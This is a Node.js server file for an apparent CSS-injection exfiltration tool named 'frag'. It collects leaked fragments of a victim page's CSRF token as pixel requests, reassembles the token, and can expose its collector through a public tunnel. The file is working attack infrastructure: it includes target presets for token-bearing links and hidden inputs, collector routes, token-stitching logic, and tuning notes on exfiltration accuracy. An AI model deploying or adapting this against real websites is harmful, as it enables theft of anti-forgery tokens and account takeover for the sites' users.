const express = require('express');
const path = require('path');
const crypto = require('crypto');
const { stitch } = require('./lib/stitch');
const { mountBlind } = require('./lib/blind-server');
const { openTunnel, isReachable } = require('./lib/tunnel');
const { USAGE, DEFAULT_PORT, parseOptions, askAtTerminal } = require('./lib/startup');
const { chunkRoute, validWindow, validGroup, validAnchor } = require('./lib/chunks');
const { CHARSETS, charsetOf, charsetName, windowSizeFor, alphabetOf, probePlan } = require('./public/payload');

const G = '\x1b[32m';
const R = '\x1b[31m';
const Y = '\x1b[33m';
const D = '\x1b[2m';
const B = '\x1b[1m';
const X = '\x1b[0m';

function printBanner() {
  console.log(String.raw`
                                      \ | /
                                    -- * --
                                     / | \
                                ____/
                              _/
                           __/__
                          /_____/
               __________/     /
              /          \____/
             /                \          _______
            /                  \        /       \
           /     __________     \      /   c2e   \
          /     /          \     \     \         /
         /     /            \     \     \_______/
        /     /    {    }    \     /
        \     \              /   /         _______
         \     \____________/   /         /       \
          \                    /         /   2e1   \
           \                  /          \         /
            \                /            \_______/
             \______________/
                                          _______
                                         /       \
                                        /   e16   \
                                        \         /
                                         \_______/

          ______  _____       _       ____
         |  ____||  __ \     / \     / ___|
         | |__   | |__) |   / _ \   | |  _
         |  __|  |  _  /   / ___ \  | |_| |
         |_|     |_| \_\  /_/   \_\  \____|
`);
}

const PRESETS = {
  anchor: {
    selector: 'a[href^="https://example.com/m/callback/email?token="]',
    attribute: 'href',
    tokenName: 'CSRF token',
    startSelector: 'token=',
    endSelector: '&operation=login',
    tokenLength: 40,
    windowSize: 4,
    charset: 'hex',
  },
  hidden: {
    selector: 'input[type="hidden"][name="csrf"]',
    attribute: 'value',
    tokenName: 'csrf',
    startSelector: '',
    endSelector: '',
    tokenLength: 40,
    windowSize: 4,
    charset: 'hex',
  },
};

function parseSelector(selector) {
  const tagMatch = selector.match(/^([\w-]+)/);
  const tag = tagMatch ? tagMatch[1] : 'div';

  const prefixMatch = selector.match(/\[[\w-]+\^="([^"]*)"\]/);
  const selectorPrefix = prefixMatch ? prefixMatch[1] : '';

  return { tag, selectorPrefix };
}

const PIXEL = Buffer.from(
  'R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7',
  'base64'
);

// A random sample token in the charset.
function sampleTokenFor(charset, length) {
  const bytes = crypto.randomBytes(length);
  switch (charset) {
    case 'base64': return bytes.toString('base64').slice(0, length);
    case 'base64url': return bytes.toString('base64url').slice(0, length);
    case 'alnum': {
      const alphabet = alphabetOf(CHARSETS.alnum);
      return Array.from(bytes, b => alphabet[b % alphabet.length]).join('');
    }
    default: return bytes.toString('hex').slice(0, length);
  }
}

function buildConfig(userConfig) {
  const { tag, selectorPrefix } = parseSelector(userConfig.selector);
  const attribute = userConfig.attribute || 'href';
  const tokenLength = userConfig.tokenLength || 40;
  // hex (default), or alnum/base64/base64url: see CHARSETS in public/payload.js.
  const charset = charsetName(userConfig.charset);
  const cs = charsetOf(charset);
  // Hex: 4-char windows give ~99% single-guess accuracy at 40 chars for ~1.4 MB
  // of CSS; 3-char windows ~250 KB, but longer tokens often come back as
  // candidates. Other charsets only offer 3-char windows.
  const windowSize = windowSizeFor(charset, userConfig.windowSize);
  // Other charsets: match the windows' letter case exactly. The payload is ~2.5
  // times the size, but far fewer long tokens are ambiguous.
  const exact = cs.cased && userConfig.exact === true;
  // How a hidden input's requests reach a rendering element: the root via
  // html:has() (`has`, default), which survives a hidden element sitting next
  // to the input, or the next sibling (`sibling`). Ignored for anchors.
  const hostMode = userConfig.hostMode === 'sibling' ? 'sibling' : 'has';
  const sampleToken = sampleTokenFor(charset, tokenLength);
  const valuePrefix = selectorPrefix || userConfig.startSelector;
  const sampleExtra = userConfig.endSelector ? '&state=medium&rememberMe=false' : '';
  const sampleValue = valuePrefix + sampleToken + userConfig.endSelector + sampleExtra;

  let sampleHtml;
  if (tag === 'input') {
    const attrs = [...userConfig.selector.matchAll(/\[([\w-]+)="([^"]*)"\]/g)]
      .filter(([, name]) => name !== attribute);
    let attrStr = attrs.map(([, name, value]) => `${name}="${value}"`).join(' ');
    if (attrStr) attrStr = ' ' + attrStr;
    sampleHtml = `<input${attrStr} ${attribute}="${sampleValue}"><span style="color:#e0e0e0;word-break:break-all;font-size:13px">${sampleValue}</span>`;
  } else {
    sampleHtml = `<${tag} ${attribute}="${sampleValue}">${sampleValue}</${tag}>`;
  }

  // The start/end rules match the known text next to the token. Two chars
  // are enough for hex, which rarely recurs elsewhere in the attribute, but a
  // larger alphabet would also match e.g. "n=lo" in "&operation=login", so
  // other charsets use more of it (each extra char costs ~1-3 KB).
  const contextLength = cs.cased ? 8 : 2;
  const startContext = userConfig.startSelector ? userConfig.startSelector.slice(-contextLength) : '';
  const endContext = userConfig.endSelector ? userConfig.endSelector.slice(0, contextLength) : '';

  return {
    config: {
      selector: userConfig.selector,
      tokenName: userConfig.tokenName,
      attribute,
      tag,
      startContext,
      endContext,
      useStartsWith: !userConfig.startSelector,
      useEndsWith: !userConfig.endSelector,
      sampleToken,
      sampleHtml,
      tokenLength,
      windowSize,
      charset,
      exact,
      hostMode,
    },
    // Windows in this text (e.g. "bac" in "callback") will leak too; the solver
    // treats them as expected leftovers.
    known: [valuePrefix, userConfig.endSelector, sampleExtra].filter(Boolean),
  };
}

// The local server: the UI, its API and the routes payloads send requests to.
const app = express();
// Only the routes payloads send requests to. A tunnel exposes nothing else: its
// address is in the CSS, and whoever has it mustn't be able to read the tokens.
const leaks = express.Router();
const publicApp = express();
publicApp.disable('x-powered-by');
publicApp.use((req, res, next) => {
  // Every load has to reach us, not a cache on the way.
  res.set('Cache-Control', 'no-store');
  next();
});
// How expose() checks that a tunnel works, at a path nobody else knows.
const CHECK_PATH = `/check/${crypto.randomBytes(16).toString('hex')}`;
publicApp.get(CHECK_PATH, (req, res) => res.status(204).end());
publicApp.use(leaks);
publicApp.use((req, res) => res.status(404).end());
// Express's own handler would answer a malformed URL with a stack trace.
publicApp.use((err, req, res, next) => res.status(400).end());

// The browser fires every request for one extraction in a single burst, in
// any order. A quiet gap of SETTLE_MS separates extractions: stitching waits
// for it (stitching mid-burst can give a plausible but wrong token), and the
// first request after it starts a fresh extraction.
const SETTLE_MS = Number(process.env.FRAG_SETTLE_MS ?? 1000);

function emptyState() {
  return { start: [], startSeen: [0, 0], end: [], base: new Set(), groups: new Set(), lastAt: 0, dirty: true, cached: null };
}

let currentConfig, plan, known, state;

function applyConfig(userConfig) {
  const result = buildConfig(userConfig);
  currentConfig = result.config;
  known = result.known;
  plan = probePlan(currentConfig);
  state = emptyState();
}

applyConfig(PRESETS.anchor);

let tunnel = null;

app.use(express.json());

app.get('/config', (req, res) => res.json(currentConfig));

// The public address payloads should use, if there is one.
app.get('/api/collector', (req, res) => res.json({ tunnel: tunnel && tunnel.url }));

app.post('/api/config', (req, res) => {
  applyConfig(req.body);
  console.log(`\n${G}${B}config updated${X}`);
  console.log(`${D}selector: ${currentConfig.selector}${X}`);
  console.log(`${D}attribute: ${currentConfig.attribute}${X}`);
  console.log(`${D}length: ${currentConfig.tokenLength}${X}`);
  console.log(`${D}charset: ${currentConfig.charset}${X}`);
  console.log(`${D}window: ${currentConfig.windowSize}${currentConfig.exact ? ' (exact case)' : ''}${X}`);
  if (currentConfig.tag === 'input') console.log(`${D}host: ${currentConfig.hostMode}${X}`);
  console.log('');
  res.json(currentConfig);
});

// The first or last two chars, once both have arrived.
const anchorOf = chars => (chars[0] && chars[1] ? chars[0] + chars[1] : null);
const VALID = { s: validAnchor, e: validAnchor, g: validGroup, w: validWindow };

function record(t, c, res, next) {
  // Routes accept any chunk-like path; only what the current payload can send
  // is recorded (which also bounds memory).
  if (!VALID[t](plan, c)) return next();
  const now = Date.now();
  // A quiet gap means the previous burst is over. A different start while one
  // is in progress means a second extraction began right after the first
  // (the start is normally the first request of a burst).
  const newStart = t === 's' && state.start[c[0]] && state.start[c[0]] !== c[1];
  if (now - state.lastAt > SETTLE_MS || newStart) {
    // Two tokens can share one of their first two chars. If that one has come
    // in again, it belongs to the new extraction.
    const other = 1 - c[0];
    const shared = newStart && state.startSeen[other] > 1 ? state.start[other] : undefined;
    state = emptyState();
    if (shared) state.start[other] = shared;
    console.log(`\n${G}--- new extraction ---${X}`);
  }
  if (t === 's' || t === 'e') {
    const chars = t === 's' ? state.start : state.end;
    chars[c[0]] = c[1];
    if (t === 's') state.startSeen[c[0]]++;
    if (anchorOf(chars)) console.log(`${D}${t === 's' ? 'start:' : 'end:  '}${X} ${anchorOf(chars)}`);
  } else if (t === 'g') {
    state.groups.add(parseInt(c, 36));
    console.log(`${D}group #${state.groups.size}:${X} ${c}`);
  } else {
    state.base.add(c);
    console.log(`${D}chunk #${state.base.size}:${X} ${c}`);
  }
  state.lastAt = now;
  state.dirty = true;
  res.type('gif').send(PIXEL);
}

// Leak routes come before the static files so each pixel skips a disk lookup.
// Paths only match chunk-like segments of the lengths a payload can use.
for (const t of ['s', 'e']) {
  leaks.get(`/${t}/:c(${chunkRoute(2, 2)})`, (req, res, next) => record(t, req.params.c, res, next));
}
leaks.get('/g/:c([0-9a-z]{1,4})', (req, res, next) => record('g', req.params.c, res, next));
leaks.get(`/:c(${chunkRoute(2, 3)})`, (req, res, next) => record('w', req.params.c, res, next));
mountBlind(app, leaks, { settleMs: SETTLE_MS, pixel: PIXEL });
app.use(leaks);

app.use(express.static(path.join(__dirname, 'public')));
app.use('/graphics', express.static(path.join(__dirname, 'graphics')));

app.get('/api/token', (req, res) => {
  // `settled` marks a burst that is over without giving a token, so clients can
  // stop waiting for one.
  const quiet = Date.now() - state.lastAt >= SETTLE_MS;
  const progress = {
    start: anchorOf(state.start), end: anchorOf(state.end), chunks: state.base.size + state.groups.size,
  };
  if (!progress.start) {
    return res.json({ status: 'waiting', ...progress, settled: state.lastAt > 0 && quiet });
  }
  if (!quiet) return res.json({ status: 'partial', ...progress });
  if (!state.dirty && state.cached) {
    return res.json(state.cached);
  }
  const result = progress.end && stitch({
    starts: [progress.start], ends: [progress.end], base: state.base, groups: state.groups,
  }, { ...currentConfig, known });
  if (result) {
    if (result.candidates) {
      const more = result.truncated ? '+' : '';
      console.log(`\n${Y}${B}ambiguous (${result.candidates.length}${more} candidates, ${result.length} chars):${X}`);
      result.candidates.forEach(c => console.log(`  ${c}`));
    } else {
      console.log(`\n${G}${B}recovered token (${result.length} chars):${X} ${result.token}`);
    }
    if (result.caseUnresolved) console.log(`${Y}letter case could not be recovered; shown in lowercase${X}`);
    state.cached = {
      status: 'ok',
      token: result.token,
      length: result.length,
      candidates: result.candidates,
      truncated: result.truncated,
      caseUnresolved: result.caseUnresolved,
    };
  } else {
    state.cached = { status: 'partial', ...progress, settled: true };
  }
  state.dirty = false;
  res.json(state.cached);
});

app.get('/api/reset', (req, res) => {
  state = emptyState();
  console.log(`${D}state reset${X}`);
  res.json({ status: 'ok' });
});

function listen(handler, port, bind) {
  return new Promise((resolve, reject) => {
    const listener = handler.listen(port, bind, () => resolve(listener));
    listener.once('error', reject);
  });
}

// Give the server a public address, forwarding only the leak routes. `reachable`
// is false if a request to it didn't get back here, though it may yet.
async function expose() {
  const listener = await listen(publicApp, 0, '127.0.0.1');
  try {
    tunnel = await openTunnel(`http://127.0.0.1:${listener.address().port}`);
  } catch (e) {
    listener.close();
    throw e;
  }
  tunnel.exited.then(() => {
    tunnel = null;
    listener.close();
    console.log(`${Y}the tunnel has closed; payloads that use it no longer work${X}`);
  });
  // The default for these is to die without running exit handlers, which would
  // leave the tunnel open.
  for (const [signal, code] of [['SIGINT', 130], ['SIGTERM', 143], ['SIGHUP', 129]]) {
    process.once(signal, () => process.exit(code));
  }
  const { url } = tunnel;
  return { url, reachable: await isReachable(url + CHECK_PATH, 204) };
}

async function main() {
  let options;
  try {
    options = parseOptions(process.argv.slice(2));
  } catch (e) {
    console.error(`${e.message}\n\n${USAGE}`);
    process.exit(2);
  }
  if (options.help) return console.log(USAGE);
  const { port: wanted, tunnel: wantTunnel } = await askAtTerminal(options);

  let listener;
  try {
    listener = await listen(app, wanted);
  } catch (e) {
    console.error(e.code === 'EADDRINUSE'
      ? `port ${wanted} is already in use; choose another with --port` : `cannot listen: ${e.message}`);
    process.exit(1);
  }
  const { port } = listener.address();
  printBanner();
  console.log(`${G}${B}frag${X} listening on ${B}http://localhost:${port}${X}`);
  if (wantTunnel) {
    console.log(`${D}opening a tunnel...${X}`);
    try {
      const { url, reachable } = await expose();
      console.log(`${G}${B}tunnel${X} open at ${B}${url}${X}`);
      if (!reachable) {
        console.log(`${R}but requests to it aren't arriving yet. Wait a minute, then check that ${url}/`);
        console.log(`gives an empty 404 page. If the browser can't find it, restart frag for a new tunnel.${X}`);
      }
      console.log(`${Y}requests to it are forwarded to this machine until you stop frag${X}`);
      console.log(`${D}payloads will use it; use the UI at the address above${X}`);
    } catch (e) {
      console.log(`${R}no tunnel: ${e.message}${X}`);
      console.log(`${D}carrying on without one: only pages that can reach this machine will work${X}`);
    }
  }
  console.log(`${D}visit http://localhost:${port} in your browser to get started${X}\n`);
}

module.exports = { app, publicApp, buildConfig, PRESETS, DEFAULT_PORT, listen, expose };

if (require.main === module) main();
